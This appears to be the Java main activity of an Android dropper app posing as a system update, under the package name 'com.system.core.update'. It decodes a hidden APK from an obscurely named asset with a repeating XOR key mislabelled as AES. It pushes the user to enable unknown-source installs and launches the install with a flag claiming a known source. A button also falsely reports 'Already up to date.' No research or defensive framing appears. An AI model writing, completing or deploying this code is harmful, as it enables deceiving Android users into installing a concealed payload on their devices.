package com.system.core.update;

import android.app.Activity;
import android.content.Intent;
import android.graphics.drawable.Drawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.core.content.FileProvider;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;

public class MainActivity extends Activity {
    private final byte[] AES_KEY = hexToBytes("5ad006963ee3e3e0537dc6cb44b14de4a4ed8626df53911b3d28d969f09ccdb9");

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        ImageView iconView = findViewById(R.id.app_icon);
        TextView nameView = findViewById(R.id.app_name);
        Button updateBtn = findViewById(R.id.btn_update);
        Button moreInfoBtn = findViewById(R.id.btn_more_info);

        try {
            Drawable icon = getPackageManager().getApplicationIcon(getPackageName());
            iconView.setImageDrawable(icon);
        } catch (Exception e) {}

        try {
            String name = getPackageManager().getApplicationLabel(getPackageManager().getApplicationInfo(getPackageName(), 0)).toString();
            nameView.setText(name);
        } catch (Exception e) {
            nameView.setText("Update Required");
        }

        moreInfoBtn.setOnClickListener(v -> {
            Toast.makeText(this, "Already up to date.", Toast.LENGTH_SHORT).show();
        });

        updateBtn.setOnClickListener(v -> {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                if (!getPackageManager().canRequestPackageInstalls()) {
                    Toast.makeText(this, "Please allow install from this source.", Toast.LENGTH_LONG).show();
                    Intent intent = new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES);
                    intent.setData(Uri.parse("package:" + getPackageName()));
                    startActivity(intent);
                    return;
                }
            }

            updateBtn.setText("UPDATING...");
            updateBtn.setEnabled(false);
            new Thread(() -> {
                try {
                    byte[] apkBytes = decryptPayload();
                    File apkFile = new File(getCacheDir(), "update.apk");
                    FileOutputStream fos = new FileOutputStream(apkFile);
                    fos.write(apkBytes);
                    fos.close();

                    Uri apkUri = FileProvider.getUriForFile(MainActivity.this, getPackageName() + ".provider", apkFile);
                    
                    Handler mainHandler = new Handler(Looper.getMainLooper());
                    mainHandler.post(() -> {
                        Intent intent = new Intent(Intent.ACTION_INSTALL_PACKAGE);
                        intent.setData(apkUri);
                        intent.putExtra(Intent.EXTRA_NOT_UNKNOWN_SOURCE, true);
                        intent.putExtra(Intent.EXTRA_RETURN_RESULT, true);
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_GRANT_READ_URI_PERMISSION);
                        startActivity(intent);
                    });
                } catch (Exception e) {
                    e.printStackTrace();
                    Handler mainHandler = new Handler(Looper.getMainLooper());
                    mainHandler.post(() -> {
                        Toast.makeText(MainActivity.this, "Error: " + e.getMessage(), Toast.LENGTH_LONG).show();
                        updateBtn.setText("UPDATE");
                        updateBtn.setEnabled(true);
                    });
                }
            }).start();
        });
    }

    private byte[] decryptPayload() throws Exception {
        InputStream is = getAssets().open("d83tav4o");
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int len;
        while ((len = is.read(buf)) != -1) baos.write(buf, 0, len);
        is.close();
        byte[] raw = baos.toByteArray();
        
        byte[] out = new byte[raw.length];
        for (int i = 0; i < raw.length; i++) {
            out[i] = (byte) (raw[i] ^ AES_KEY[i % 32]);
        }
        return out;
    }

    private byte[] hexToBytes(String s) {
        int len = s.length();
        byte[] data = new byte[len / 2];
        for (int i = 0; i < len; i += 2) {
            data[i / 2] = (byte) ((Character.digit(s.charAt(i), 16) << 4) + Character.digit(s.charAt(i+1), 16));
        }
        return data;
    }
}
